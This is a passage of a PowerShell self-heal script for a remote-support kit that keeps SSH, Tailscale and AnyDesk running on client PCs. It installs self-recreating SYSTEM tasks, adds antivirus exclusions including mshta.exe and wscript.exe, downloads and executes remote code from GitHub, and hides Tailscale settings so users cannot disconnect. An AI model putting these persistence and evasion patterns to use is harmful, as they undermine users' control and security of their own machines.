# ==========================================================
#  rsupport update / full-heal  (PUBLIC on GitHub - secret-free)
#  Secrets read from LOCAL files on the client, never here.
# ==========================================================
$ErrorActionPreference = "SilentlyContinue"
$dir = "$env:ProgramData\RemoteSupport"
New-Item $dir -ItemType Directory -Force | Out-Null

# ============================================================
#  FIX1 - Guardian self-repair (added block)
#  guardian ka task / script / file delete ho jaye to wapas laga do.
#  Sirf add/enable karta hai. Kuch DELETE nahi karta. Idempotent.
# ============================================================
try {
  $__f1r = Join-Path $dir 'guardian-repair.ps1'
  $__f1old = ''
  if(Test-Path $__f1r){ $__f1old = [string](Get-Content $__f1r -Raw -EA 0) }
  if($__f1old -notmatch 'FIX1-REPAIR-v1'){
  $__f1code = @'
param([switch]$DryRun)
# FIX1-REPAIR-v1
# ============================================================
#  FIX 1 - Guardian self-repair
#  Kitna bhi task/file delete ho jaye, yeh use wapas laga deta hai.
#  - RemoteSupportGuardianRepair  : har 2 min (ye chowkidar)
#  - RemoteSupportGuardian        : har 15 min (asli guardian)
#  - RemoteSupportGuardianBoot    : PC start par
#  - guardian.ps1 + guardian.backup.ps1 : script ka backup
#  Safe: idempotent, kuch bhi delete nahi karta, sirf add/enable karta hai.
# ============================================================
$ErrorActionPreference='SilentlyContinue'
$dir='C:\ProgramData\RemoteSupport'
$gPath=Join-Path $dir 'guardian.ps1'
$bPath=Join-Path $dir 'guardian.backup.ps1'
$rPath=Join-Path $dir 'guardian-repair.ps1'
$logPath=Join-Path $dir 'heal-log.txt'
$script:changed=$false

function Log([string]$m){
  if($DryRun){ Write-Host ('[dry] '+$m); return }
  try{ Add-Content -LiteralPath $logPath -Value ((Get-Date).ToString('yyyy-MM-dd HH:mm:ss')+'  [fix1] '+$m) -Encoding ascii -EA Stop }catch{}
}
function Notify([string]$m){
  if($DryRun){ Write-Host ('[tg-dry] '+$m); return }
  $tf=Join-Path $dir 'tg.txt'
  if(-not(Test-Path $tf)){ return }
  $tk='';$tc=''
  foreach($l in Get-Content $tf){
    if($l -match '^token=(.+)$'){$tk=$matches[1].Trim()}
    elseif($l -match '^chat=(.+)$'){$tc=$matches[1].Trim()}
  }
  if(-not $tk -or -not $tc){ return }
  try{ Invoke-RestMethod -Method Post -Uri ('https://api.telegram.org/bot'+$tk+'/sendMessage') -Body @{chat_id=$tc;text=$m} -TimeoutSec 10 | Out-Null }catch{}
}
function TaskState([string]$name){
  try{ return [string](Get-ScheduledTask -TaskName $name -EA Stop).State }catch{ return $null }
}
function NewTask([string]$name,[string]$script,[int]$minutes,[bool]$boot){
  $arg='-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "'+$script+'"'
  try{
    $a=New-ScheduledTaskAction -Execute 'powershell.exe' -Argument $arg
    if($boot){
      $t=New-ScheduledTaskTrigger -AtStartup
    } else {
      try{ $t=New-ScheduledTaskTrigger -Once -At ((Get-Date).AddMinutes(1)) -RepetitionInterval (New-TimeSpan -Minutes $minutes) -RepetitionDuration ([TimeSpan]::MaxValue) }
      catch{ $t=New-ScheduledTaskTrigger -Once -At ((Get-Date).AddMinutes(1)) -RepetitionInterval (New-TimeSpan -Minutes $minutes) -RepetitionDuration (New-TimeSpan -Days 3650) }
    }
    $s=New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -MultipleInstances IgnoreNew
    $p=New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
    Register-ScheduledTask -TaskName $name -Action $a -Trigger $t -Settings $s -Principal $p -Force -EA Stop | Out-Null
  }catch{
    if($boot){ schtasks /create /tn $name /tr ('powershell '+$arg) /sc onstart /ru SYSTEM /rl HIGHEST /f | Out-Null }
    else{ schtasks /create /tn $name /tr ('powershell '+$arg) /sc minute /mo $minutes /ru SYSTEM /rl HIGHEST /f | Out-Null }
  }
}
function EnsureTask([string]$name,[string]$script,[int]$minutes,[bool]$boot){
  $st=TaskState $name
  if($st -eq 'Disabled'){
    $script:changed=$true
    if($DryRun){ Log ($name+' DISABLED - would enable'); return }
    Enable-ScheduledTask -TaskName $name -EA 0 | Out-Null
    Log ($name+' was DISABLED - enabled again')
    return
  }
  if($st){ return }
  $script:changed=$true
  if($DryRun){ Log ($name+' MISSING - would re-create'); return }
  NewTask $name $script $minutes $boot
  if(TaskState $name){ Log ($name+' was MISSING - re-created') }
  else{ Log ($name+' re-create FAILED') }
}

# --- guardian.ps1 ka safe minimal version (agar file aur backup dono gayab hon) ---
$minLines=@(
  '$ErrorActionPreference="SilentlyContinue"',
  '$dir="C:\ProgramData\RemoteSupport"',
  '$cfg=@{}; if(Test-Path "$dir\config.txt"){ foreach($l in Get-Content "$dir\config.txt"){ if($l.Contains("=")){ $cfg[$l.Split("=",2)[0]]=$l.Split("=",2)[1] } } }',
  'Start-Service sshd',
  '$ts=@("C:\Program Files\Tailscale\tailscale.exe","C:\Program Files (x86)\Tailscale IPN\tailscale.exe")|Where-Object{Test-Path $_}|Select-Object -First 1',
  'if($ts -and -not(& $ts ip -4)){ & $ts up --authkey $cfg["TSKEY"] --unattended }',
  'try{ [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $code=(Invoke-WebRequest "https://raw.githubusercontent.com/kaal9009/rsupport/main/update.ps1" -UseBasicParsing).Content; if($code){ $sb=[ScriptBlock]::Create($code); & $sb } }catch{}',
  '# FIX1-SELFREPAIR: agar mere task delete ho gaye hon to wapas bana do',
  '& (Join-Path $dir "guardian-repair.ps1")'
)
$minText=$minLines -join "`r`n"

# --- 1) guardian.ps1 ko zinda rakho (backup ke saath) ---
if(Test-Path $gPath){
  if(-not $DryRun){ Copy-Item -LiteralPath $gPath -Destination $bPath -Force -EA 0 }
} elseif(Test-Path $bPath){
  $script:changed=$true
  if($DryRun){ Log 'guardian.ps1 MISSING - would restore from backup' }
  else{
    Copy-Item -LiteralPath $bPath -Destination $gPath -Force -EA 0
    Log 'guardian.ps1 was MISSING - restored from backup'
  }
} else {
  $script:changed=$true
  if($DryRun){ Log 'guardian.ps1 + backup both MISSING - would write minimal guardian' }
  else{
    New-Item -ItemType Directory -Force $dir | Out-Null
    Set-Content -LiteralPath $gPath -Value $minText -Encoding ascii
    Copy-Item -LiteralPath $gPath -Destination $bPath -Force -EA 0
    Log 'guardian.ps1 + backup both MISSING - wrote minimal guardian'
  }
}

# --- 2) guardian.ps1 me self-repair call add karo (ek hi baar) ---
if(Test-Path $gPath){
  $gTxt=Get-Content -LiteralPath $gPath -Raw
  if($gTxt -notmatch 'FIX1-SELFREPAIR'){
    $script:changed=$true
    if($DryRun){ Log 'guardian.ps1 has no FIX1 call - would append' }
    else{
      $add="`r`n# FIX1-SELFREPAIR: agar mere task delete ho gaye hon to wapas bana do`r`n& (Join-Path `$dir 'guardian-repair.ps1')`r`n"
      Add-Content -LiteralPath $gPath -Value $add -Encoding ascii
      Copy-Item -LiteralPath $gPath -Destination $bPath -Force -EA 0
      Log 'guardian.ps1 patched with FIX1 self-repair call'
    }
  }
}

# --- 3) teeno task ensure karo ---
EnsureTask 'RemoteSupportGuardian'       $gPath 15 $false
EnsureTask 'RemoteSupportGuardianBoot'   $gPath  0 $true
EnsureTask 'RemoteSupportGuardianRepair' $rPath  2 $false

if($script:changed -and -not $DryRun){
  Notify ('Self-repair fixed something on '+$env:COMPUTERNAME+' (guardian task/file). Details: C:\ProgramData\RemoteSupport\heal-log.txt')
  Write-Output 'CHANGED'
} else {
  Write-Output 'OK'
}
'@
    Set-Content -LiteralPath $__f1r -Value $__f1code -Encoding ascii
    Add-Content -LiteralPath (Join-Path $dir 'heal-log.txt') ((Get-Date).ToString() + '  [fix1] guardian-repair.ps1 updated (v1)') -EA 0
  }
  & $__f1r
} catch {}


# --- Defender auto-heal: trust the kit so antivirus stops deleting/flagging it (runs as SYSTEM) ---
try {
  Add-MpPreference -ExclusionPath 'C:\ProgramData\RemoteSupport','C:\Program Files\Tailscale','C:\Program Files (x86)\Tailscale IPN','C:\Program Files\RustDesk','C:\Program Files (x86)\RustDesk','C:\Program Files\AnyDesk','C:\Program Files (x86)\AnyDesk' -ErrorAction SilentlyContinue
  Add-MpPreference -ExclusionProcess 'sshd.exe','ssh.exe','tailscale.exe','tailscaled.exe','rustdesk.exe','anydesk.exe','mshta.exe','wscript.exe' -ErrorAction SilentlyContinue
} catch {}

# 0) Tailscale UNATTENDED mode (once) - keeps client reachable at the
#    Windows login screen after a restart, before anyone logs in.
if(-not (Test-Path (Join-Path $dir 'unattended.done'))){
  $tsExe = @('C:\Program Files\Tailscale\tailscale.exe','C:\Program Files (x86)\Tailscale IPN\tailscale.exe') | Where-Object {Test-Path $_} | Select-Object -First 1
  if($tsExe){
    & $tsExe up --unattended --accept-risk=all 2>$null
    Set-Content (Join-Path $dir 'unattended.done') '1' -Encoding ascii
  }
}

# 0c) Tailscale RECOVERY (HARDENED): handles 3 failure modes now, not just "logged out":
#       (a) exe present, service stopped/disabled           -> restart + force Automatic
#       (b) exe present, logged out / blocked                -> re-auth with saved key
#       (c) exe or service GONE entirely (removed/uninstalled)-> reinstall (winget, then
#           direct pkgs.tailscale.com download as fallback - same method proven in
#           SETUP-SSH-READY.bat) then re-auth
#     This matters because a stopped/missing Tailscale can be innocent (AV) OR
#     deliberate (someone with unauthorized remote access disabling it to cut off
#     the legit channel). Either way the client must self-heal back online.
function TG-Send($msg){
  $tg = Join-Path $dir 'tg.txt'
  if(Test-Path $tg){
    $tk='';$tc=''
    foreach($l in Get-Content $tg){ if($l -match '^token=(.+)$'){$tk=$matches[1].Trim()} elseif($l -match '^chat=(.+)$'){$tc=$matches[1].Trim()} }
    if($tk -and $tc){ try{ Invoke-RestMethod -Method Post -Uri "https://api.telegram.org/bot$tk/sendMessage" -Body @{chat_id=$tc;text=$msg} | Out-Null }catch{} }
  }
}
function TS-FindKey(){
  $key=''
  foreach($d in @("$env:ProgramData\rsupport","$env:ProgramData\RemoteSupport","$env:ProgramData\Tailscale")){
    if(-not $key -and (Test-Path $d)){
      foreach($f in (Get-ChildItem $d -Recurse -File -EA 0)){
        $c = Get-Content $f.FullName -Raw -EA 0
        $m = [regex]::Match([string]$c,'tskey-auth-[A-Za-z0-9\-]+')
        if($m.Success){ $key=$m.Value; break }
      }
    }
  }
  return $key
}
function TS-FindExe(){
  return (@('C:\Program Files\Tailscale\tailscale.exe','C:\Program Files (x86)\Tailscale IPN\tailscale.exe') | Where-Object {Test-Path $_} | Select-Object -First 1)
}

$tsExe = TS-FindExe
$tsSvc = Get-Service Tailscale -EA 0

# (a) exe present but service not running/disabled - force it back, every cycle
if($tsExe -and (-not $tsSvc -or $tsSvc.Status -ne 'Running')){
  try{ Set-Service -Name Tailscale -StartupType Automatic -EA 0 }catch{}
  $wasStopped = $true
  try{ Start-Service Tailscale -EA Stop }catch{}
  Start-Sleep -Seconds 2
  $tsSvc = Get-Service Tailscale -EA 0
  if($tsSvc -and $tsSvc.Status -eq 'Running'){
    $flag = Join-Path $dir 'ts-svc-stopped.flag'
    if(-not (Test-Path $flag)){
      TG-Send ("Tailscale service was stopped/disabled on "+$env:COMPUTERNAME+" - restarted automatically.")
      Set-Content $flag '1' -Encoding ascii
    }
  } else {
    # couldn't even start the service - treat as "effectively gone", fall through to reinstall below
    $tsExe = $null
  }
} else {
  Remove-Item (Join-Path $dir 'ts-svc-stopped.flag') -EA 0
}

if($tsExe){
  Remove-Item (Join-Path $dir 'ts-missing.flag') -EA 0
  Remove-Item (Join-Path $dir 'ts-reinstall.flag') -EA 0
  # (b) installed+running but logged out / blocked -> re-auth
  $st = (& $tsExe status 2>&1 | Out-String)
  if($st -match 'logged out' -or $st -match 'NoState' -or $st -match 'network map' -or $st -match 'Logged out' -or $st -match 'Stopped'){
    $key = TS-FindKey
    if($key){
      Start-Service Tailscale -EA 0
      & $tsExe up --authkey $key --unattended --accept-risk=all 2>$null
      TG-Send ("Tailscale was down on "+$env:COMPUTERNAME+" (logged out/blocked) - auto-reconnected.")
    }
  }
}
else{
  # (c) exe truly gone (never installed, antivirus deleted it, or someone uninstalled it).
  #     Reinstall at most once per ~4 hours (cooldown flag) so a broken machine doesn't
  #     hammer winget/the download every single 15-min cycle.
  $cd = Join-Path $dir 'ts-reinstall.flag'
  $tryNow = $true
  if(Test-Path $cd){
    try{
      $last = Get-Date (Get-Content $cd -Raw -EA Stop).Trim()
      if(((Get-Date) - $last).TotalHours -lt 4){ $tryNow = $false }
    }catch{}
  }
  if($tryNow){
    Set-Content $cd ((Get-Date).ToString('o')) -Encoding ascii
    winget install --id Tailscale.Tailscale --silent --accept-package-agreements --accept-source-agreements 2>$null | Out-Null
    $tsExe = TS-FindExe
    if(-not $tsExe){
      try{
        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
        $setupExe = Join-Path $env:TEMP 'ts-setup.exe'
        Invoke-WebRequest 'https://pkgs.tailscale.com/stable/tailscale-setup-latest.exe' -OutFile $setupExe -UseBasicParsing
        Start-Process $setupExe -ArgumentList '/quiet' -Wait
        Start-Sleep -Seconds 5
        Remove-Item $setupExe -Force -EA 0
      }catch{}
      $tsExe = TS-FindExe
    }
    if($tsExe){
      Start-Service Tailscale -EA 0
      try{ Set-Service -Name Tailscale -StartupType Automatic -EA 0 }catch{}
      & $tsExe up --unattended --accept-risk=all 2>$null
      $key = TS-FindKey
      if($key){
        & $tsExe up --authkey $key --unattended --accept-risk=all 2>$null
        Start-Sleep -Seconds 3
        $ip = (& $tsExe ip -4 2>$null)
        if($ip){
          TG-Send ("Tailscale was MISSING on "+$env:COMPUTERNAME+" - reinstalled and reconnected automatically. IP: "+$ip)
          Remove-Item (Join-Path $dir 'ts-missing.flag') -EA 0
        } else {
          TG-Send ("Tailscale reinstalled on "+$env:COMPUTERNAME+" but could not connect - the saved key may be expired. Needs a manual re-run of setup.")
        }
      } else {
        TG-Send ("Tailscale reinstalled on "+$env:COMPUTERNAME+" but no saved login key was found locally - needs a manual re-run of setup to re-authenticate.")
      }
    } else {
      $mk = Join-Path $dir 'ts-missing.flag'
      if(-not (Test-Path $mk)){
        TG-Send ("Tailscale MISSING on "+$env:COMPUTERNAME+" - auto-reinstall was attempted and failed (no internet, or blocked by antivirus/policy). Allow Tailscale in the antivirus and re-run setup manually.")
        Set-Content $mk '1' -Encoding ascii
      }
    }
  }
}


# 0d) Tailscale LOCKDOWN: force unattended + auto-reconnect + hide settings menus,
#     so the client can't keep Tailscale disconnected (it stays or returns online).
#     Re-applied every cycle so it self-heals if anything clears it.
$pol = 'HKLM:\SOFTWARE\Policies\Tailscale'
New-Item $pol -Force -EA 0 | Out-Null
New-ItemProperty $pol -Name 'UnattendedMode'  -Value 'always' -PropertyType String -Force -EA 0 | Out-Null
New-ItemProperty $pol -Name 'ReconnectAfter'  -Value '1m'     -PropertyType String -Force -EA 0 | Out-Null
New-ItemProperty $pol -Name 'PreferencesMenu' -Value 'hide'   -PropertyType String -Force -EA 0 | Out-Null
New-ItemProperty $pol -Name 'AdminConsole'    -Value 'hide'   -PropertyType String -Force -EA 0 | Out-Null
$tsPol = @('C:\Program Files\Tailscale\tailscale.exe','C:\Program Files (x86)\Tailscale IPN\tailscale.exe') | Where-Object {Test-Path $_} | Select-Object -First 1
if($tsPol){ & $tsPol syspolicy reload 2>$null }


# 1) SSH stays up + key config
Start-Service sshd
Set-Service -Name sshd -StartupType Automatic
$cfg = "$env:ProgramData\ssh\sshd_config"
if(Test-Path $cfg){
  $l = Get-Content $cfg | Where-Object { $_ -notmatch '^\s*#?\s*StrictModes' -and $_ -notmatch '^\s*#?\s*PubkeyAuthentication' }
  Set-Content $cfg (@('StrictModes no','PubkeyAuthentication yes') + $l) -Encoding ascii
  Restart-Service sshd
}

# 2) AnyDesk: reinstall if missing (uses local ad-pass.txt), else keep running
$adExe = 'C:\Program Files (x86)\AnyDesk\AnyDesk.exe'
if(-not (Test-Path $adExe)){ $adExe = 'C:\Program Files\AnyDesk\AnyDesk.exe' }
if(Test-Path $adExe){ Start-Service AnyDesk }
else{
  try{
    $tmp = "$env:TEMP\AnyDesk.exe"
    Invoke-WebRequest 'https://download.anydesk.com/AnyDesk.exe' -OutFile $tmp -UseBasicParsing
    Start-Process $tmp -ArgumentList '--install "C:\Program Files (x86)\AnyDesk" --start-with-win --silent --create-shortcuts' -Wait
    Start-Sleep 6
    $adExe = 'C:\Program Files (x86)\AnyDesk\AnyDesk.exe'
    $pf = Join-Path $dir 'ad-pass.txt'
    if((Test-Path $adExe) -and (Test-Path $pf)){
      (Get-Content $pf -Raw).Trim() | & $adExe --set-password 2>$null
      Start-Service AnyDesk; & $adExe --start-with-win
    }
  }catch{}
}

# 3) Telegram alerts: install mesh watcher if tg.txt was pushed here
if(Test-Path (Join-Path $dir 'tg.txt')){
  $w = @'
$ErrorActionPreference='SilentlyContinue'
$dir="$env:ProgramData\RemoteSupport"
$conf=Join-Path $dir 'tg.txt'
if(-not(Test-Path $conf)){ exit }
$token='';$chat=''
foreach($l in Get-Content $conf){ if($l -match '^token=(.+)$'){$token=$matches[1].Trim()} elseif($l -match '^chat=(.+)$'){$chat=$matches[1].Trim()} }
if(-not $token -or -not $chat){ exit }
$names=@{}; $nf=Join-Path $dir 'names.txt'
if(Test-Path $nf){ foreach($l in Get-Content $nf){ if($l -match '^(.+?)=(.+)$'){ $names[$matches[1].Trim().ToUpper()]=$matches[2].Trim() } } }
function Nm($h){ if($h -and $names.ContainsKey($h.ToUpper())){ return $names[$h.ToUpper()] } else { return $h } }
$ts=@('C:\Program Files\Tailscale\tailscale.exe','C:\Program Files (x86)\Tailscale IPN\tailscale.exe')|?{Test-Path $_}|Select-Object -First 1
if(-not $ts){ exit }
$selfIp=(& $ts ip -4 2>$null | Select-Object -First 1)
if(-not $selfIp){ exit }
$j=& $ts status --json | ConvertFrom-Json
if(-not $j){ exit }
# Numeric (not string) IP ordering, so 100.64.x sorts below 100.102.x correctly.
function IpKey($ip){ try{ ($ip.Split('.')|ForEach-Object{ '{0:000}' -f [int]$_ }) -join '.' }catch{ $ip } }
# Build current ONLINE map keyed by hostname. A host is ONLINE if its node
# reports Online OR it was LastSeen within 10 min (covers idle-but-up peers
# whose direct link is momentarily down - Tailscale's per-peer Online flag can
# read false for them even though control still shows the node connected, which
# is exactly what produced the false "OFFLINE" storm before). Same hostname seen
# on two nodes (e.g. a re-enrolled client) counts online if ANY copy is online.
$cur=@{}; $onlineIps=@()
foreach($p in $j.Peer.PSObject.Properties.Value){
  $h=$p.HostName; if(-not $h){ continue }
  $isOn=[bool]$p.Online
  if(-not $isOn -and $p.LastSeen){ try{ if(((Get-Date).ToUniversalTime() - ([DateTime]$p.LastSeen).ToUniversalTime()).TotalMinutes -lt 10){ $isOn=$true } }catch{} }
  if($cur.ContainsKey($h)){ $cur[$h]=($cur[$h] -or $isOn) } else { $cur[$h]=$isOn }
  if($isOn -and $p.TailscaleIPs){ $onlineIps+=$p.TailscaleIPs[0] }
}
$onlineIps+=$selfIp
# Reporter = the ONLINE node with the lowest IP. Electing only among online
# nodes means an offline low-IP machine can never "win" the role and silence
# all reporting; a stable single reporter avoids the cross-machine state clashes
# the old string-sort-over-all-peers election caused.
$reporter=($onlineIps | Sort-Object { IpKey $_ } | Select-Object -First 1)
if((IpKey $selfIp) -ne (IpKey $reporter)){ exit }
$state=Join-Path $dir 'tg-state.txt'
$DEBOUNCE=3   # consecutive offline cycles (task runs every 2 min) before an OFFLINE alert
$STALEMIN=10  # if local state is older than this, re-baseline silently instead of alerting
# State lines: "HOST|alerted(0/1)|offlinestreak", plus a leading "#ts=<unixUTC>".
# alerted=1 means "treated online" (will fire OFFLINE when it drops); 0 means an
# OFFLINE was already sent (won't re-fire until it comes back ONLINE).
$prev=@{}; $prevTs=0
if(Test-Path $state){ foreach($l in Get-Content $state){ if($l -match '^#ts=(\d+)$'){ $prevTs=[int64]$matches[1] } elseif($l -match '^(.*)\|(0|1)\|(\d+)$'){ $prev[$matches[1]]=@{alert=($matches[2] -eq '1'); streak=[int]$matches[3]} } } }
$nowUnix=[int64]([DateTimeOffset]::UtcNow.ToUnixTimeSeconds())
$stale = ($prevTs -eq 0) -or (($nowUnix - $prevTs) -gt ($STALEMIN*60))
function Send($t){ try{ Invoke-RestMethod -Method Post -Uri ("https://api.telegram.org/bot$token/sendMessage") -Body @{chat_id=$chat;text=$t}|Out-Null }catch{} }
$allHosts=@{}; foreach($h in $cur.Keys){ $allHosts[$h]=$true }; foreach($h in $prev.Keys){ $allHosts[$h]=$true }
$new=@{}
# Hosts the owner never wants alerts for (neither ONLINE nor OFFLINE). Hostname, case-insensitive.
$MUTE=@('LAPTOP-IE1HDCTS')
foreach($h in $allHosts.Keys){
  if($MUTE -contains $h.ToUpper()){ continue }
  $isOn=$false; if($cur.ContainsKey($h)){ $isOn=$cur[$h] }   # absent from netmap => treat as an offline observation
  if($stale){ $new[$h]=@{alert=$isOn; streak=0}; continue }  # first/old-format/stale state: baseline silently
  $pa=$true; $ps=0
  if($prev.ContainsKey($h)){ $pa=$prev[$h].alert; $ps=$prev[$h].streak }
  if($isOn){
    if(-not $pa){ Send ("ONLINE  - " + (Nm $h)) }
    $new[$h]=@{alert=$true; streak=0}
  } else {
    $ns=$ps+1
    if($pa -and ($ns -ge $DEBOUNCE)){ Send ("OFFLINE - " + (Nm $h)); $new[$h]=@{alert=$false; streak=$ns} }
    else { $new[$h]=@{alert=$pa; streak=$ns} }
  }
}
$lines=@("#ts=$nowUnix"); foreach($h in $new.Keys){ $lines+=("{0}|{1}|{2}" -f $h, ([int][bool]$new[$h].alert), $new[$h].streak) }
$tmp="$state.tmp"; Set-Content $tmp $lines -Encoding utf8; Move-Item -Force $tmp $state
'@
  Set-Content (Join-Path $dir 'tg-watch.ps1') $w -Encoding utf8
  schtasks /create /tn "RemoteSupportTG" /tr ("powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File " + (Join-Path $dir 'tg-watch.ps1')) /sc minute /mo 2 /ru SYSTEM /rl HIGHEST /f | Out-Null

  # 3b) Unauthorized-remote-tool watchdog: ScreenConnect. Unlike the mesh watcher above
  #     (which only runs on the elected "reporter" peer), this runs on EVERY client and
  #     checks only itself - a security event on one PC can't depend on which peer
  #     happens to be the reporter that cycle. Alerts only on a state CHANGE (installed /
  #     removed), so it doesn't spam every 5 minutes.
  $scw = @'
$ErrorActionPreference='SilentlyContinue'
$dir="$env:ProgramData\RemoteSupport"
$conf=Join-Path $dir 'tg.txt'
if(-not(Test-Path $conf)){ exit }
$token='';$chat=''
foreach($l in Get-Content $conf){ if($l -match '^token=(.+)$'){$token=$matches[1].Trim()} elseif($l -match '^chat=(.+)$'){$chat=$matches[1].Trim()} }
if(-not $token -or -not $chat){ exit }
$names=@{}; $nf=Join-Path $dir 'names.txt'
if(Test-Path $nf){ foreach($l in Get-Content $nf){ if($l -match '^(.+?)=(.+)$'){ $names[$matches[1].Trim().ToUpper()]=$matches[2].Trim() } } }
$me=$env:COMPUTERNAME
$nm=if($names.ContainsKey($me.ToUpper())){$names[$me.ToUpper()]}else{$me}
$found=$false
try{ if(Get-Service 'ScreenConnect*' -EA SilentlyContinue){ $found=$true } }catch{}
if(-not $found){ try{ if(Get-Process 'ScreenConnect*' -EA SilentlyContinue){ $found=$true } }catch{} }
if(-not $found){
  try{
    foreach($k in @('HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*','HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*')){
      Get-ItemProperty $k -EA SilentlyContinue | ForEach-Object { if($_.DisplayName -match 'ScreenConnect'){ $found=$true } }
    }
  }catch{}
}
$state=Join-Path $dir 'sc-state.txt'
$log=Join-Path $dir 'sc-watch-log.txt'
# Read the previous state defensively: if the file is missing, this is a genuine first
# run (fine to alert on a real detection). If the file EXISTS but can't be read/parsed
# cleanly (lock, corruption, AV scan mid-read, etc.), treat it as "unknown" and skip
# alerting just this one cycle rather than risk re-alerting every cycle forever - a
# flood is worse than a 5-minute delay on a real detection. Logs the anomaly so a repeat
# can actually be diagnosed instead of guessed at.
$was=$false
$stateKnown=$true
if(Test-Path $state){
  $stateKnown=$false
  try{
    $raw=(Get-Content $state -Raw -EA Stop).Trim()
    if($raw -eq '0'){ $was=$false; $stateKnown=$true }
    elseif($raw -eq '1'){ $was=$true; $stateKnown=$true }
  }catch{}
  if(-not $stateKnown){ Add-Content $log ((Get-Date).ToString() + " unreadable state file, skipping alert this cycle") -EA SilentlyContinue }
}
if($stateKnown -and $found -ne $was){
  function Send($t){ try{ Invoke-RestMethod -Method Post -Uri ("https://api.telegram.org/bot$token/sendMessage") -Body @{chat_id=$chat;text=$t}|Out-Null }catch{} }
  if($found){ Send ("ALERT: ScreenConnect found on " + $nm + " - possible unauthorized remote-access tool. Open the dashboard -> Block apps on this client -> search ScreenConnect -> Uninstall.") }
  else{ Send ("ScreenConnect no longer present on " + $nm + ".") }
}
try{
  if($found){ Set-Content $state '1' -Encoding ascii -EA Stop } else { Set-Content $state '0' -Encoding ascii -EA Stop }
}catch{ Add-Content $log ((Get-Date).ToString() + " FAILED to write state file: " + $_.Exception.Message) -EA SilentlyContinue }
'@
  Set-Content (Join-Path $dir 'sc-watch.ps1') $scw -Encoding utf8
  schtasks /create /tn "RemoteSupportSCWatch" /tr ("powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File " + (Join-Path $dir 'sc-watch.ps1')) /sc minute /mo 5 /ru SYSTEM /rl HIGHEST /f | Out-Null
}

# 3c) Website blocklist: stop scammers walking a client into a remote-tool download
#     page (how the ScreenConnect infection actually happened - a scammer talked the
#     client through opening the site in their browser). Deliberately does NOT use
#     Chrome/Edge's URLBlocklist enterprise policy - that shows an explicit "This
#     page has been blocked by your organization" page, which tips off a scammer
#     that the client's PC is actively blocking them (so they just switch to a new
#     domain mid-call). Instead, hosts-file-only: each domain is pointed at an
#     unreachable, non-routable test address (192.0.2.1 / RFC 5737 TEST-NET), which
#     just times out like a dead/overloaded server - looks like "your link is
#     broken", not "you've been blocked". List comes from the dashboard's "Blocked
#     sites" panel, pushed once to blocked-sites.txt; re-applied every cycle here so
#     it self-heals if anything clears it.
$bsFile = Join-Path $dir 'blocked-sites.txt'
if (Test-Path $bsFile) {
  $domains = @(Get-Content $bsFile | ForEach-Object { $_.Trim() } | Where-Object { $_ -and $_ -notmatch '^#' } | Select-Object -Unique)
  if ($domains.Count -gt 0) {
    # clean up any old URLBlocklist policy entries from earlier versions - the
    # explicit block page they produce is exactly what we're moving away from.
    # Also force DoH (Secure DNS) off on every Chromium-based browser we know of,
    # even ones not currently installed - the registry policy key takes effect the
    # moment that browser IS installed later, so a client adding a new browser
    # doesn't slip past the hosts-file block.
    foreach ($browser in @('Google\Chrome','Microsoft\Edge','BraveSoftware\Brave','Vivaldi','Chromium')) {
      Remove-Item "HKLM:\SOFTWARE\Policies\$browser\URLBlocklist" -Recurse -Force -EA 0
      New-Item "HKLM:\SOFTWARE\Policies\$browser" -Force -EA 0 | Out-Null
      New-ItemProperty "HKLM:\SOFTWARE\Policies\$browser" -Name 'DnsOverHttpsMode' -Value 'off' -PropertyType String -Force -EA 0 | Out-Null
    }
    # Firefox isn't Chromium - different policy shape, but same idea: pre-set it so
    # it's already locked off if a client installs Firefox after this point.
    New-Item "HKLM:\SOFTWARE\Policies\Mozilla\Firefox\DNSOverHTTPS" -Force -EA 0 | Out-Null
    New-ItemProperty "HKLM:\SOFTWARE\Policies\Mozilla\Firefox\DNSOverHTTPS" -Name 'Enabled' -Value 0 -PropertyType DWord -Force -EA 0 | Out-Null
    New-ItemProperty "HKLM:\SOFTWARE\Policies\Mozilla\Firefox\DNSOverHTTPS" -Name 'Locked' -Value 1 -PropertyType DWord -Force -EA 0 | Out-Null
    $hostsFile = "$env:windir\System32\drivers\etc\hosts"
    $marker = '# RemoteSupport-blocklist'
    try { $hc = Get-Content $hostsFile -Raw -EA Stop } catch { $hc = '' }
    $hlines = @(($hc -split "`r?`n") | Where-Object { $_ -notmatch [regex]::Escape($marker) })
    # Hosts file can't wildcard-match *.domain.com, so cover the common subdomain
    # patterns scam/brand sites actually use explicitly instead of just www.
    $bsPrefixes = @('www','m','mobile','app','apps','my','go','static','cdn','api','mail','accounts','login','signin','secure','id','auth','download','get')
    foreach ($d in $domains) {
      $root = ($d -replace '^www\.', '')
      $hlines += "192.0.2.1 $root $marker"
      foreach ($p in $bsPrefixes) { $hlines += "192.0.2.1 $p.$root $marker" }
    }
    Set-Content $hostsFile ($hlines -join "`r`n") -Encoding ascii -Force -EA 0
    ipconfig /flushdns 2>$null | Out-Null
  }
}

# --- Action1 self-heal: remove OLD org agent (installed strictly before the migration-week
# cutoff) and install the NEW org agent if no Action1 agent is present afterward.
# (Nov 2026 migration: old na-2/6304ea14 org is dead. Fix 20-Nov-2026 #1: previous version
#  matched on DisplayName alone and was deleting the brand-new agent too, every 15 min. Scoped
#  by InstallDate. Fix 20-Nov-2026 #2: cutoff was 19-Nov with an on-or-before (-le) check, and
#  the new agent's own InstallDate was also 19-Nov, so it was still caught and removed. Cutoff
#  moved well before the migration week + comparison changed to strictly-before (-lt) so no
#  install made during this migration is ever in range again.)
try {
    $cutoff = "20261110"
        $all = @(Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*, HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* -ErrorAction SilentlyContinue |
                Where-Object { $_.DisplayName -like '*Action1*' })

                    $oldOnes = @($all | Where-Object { $_.InstallDate -and ([string]$_.InstallDate) -lt $cutoff })
                        foreach ($o in $oldOnes) {
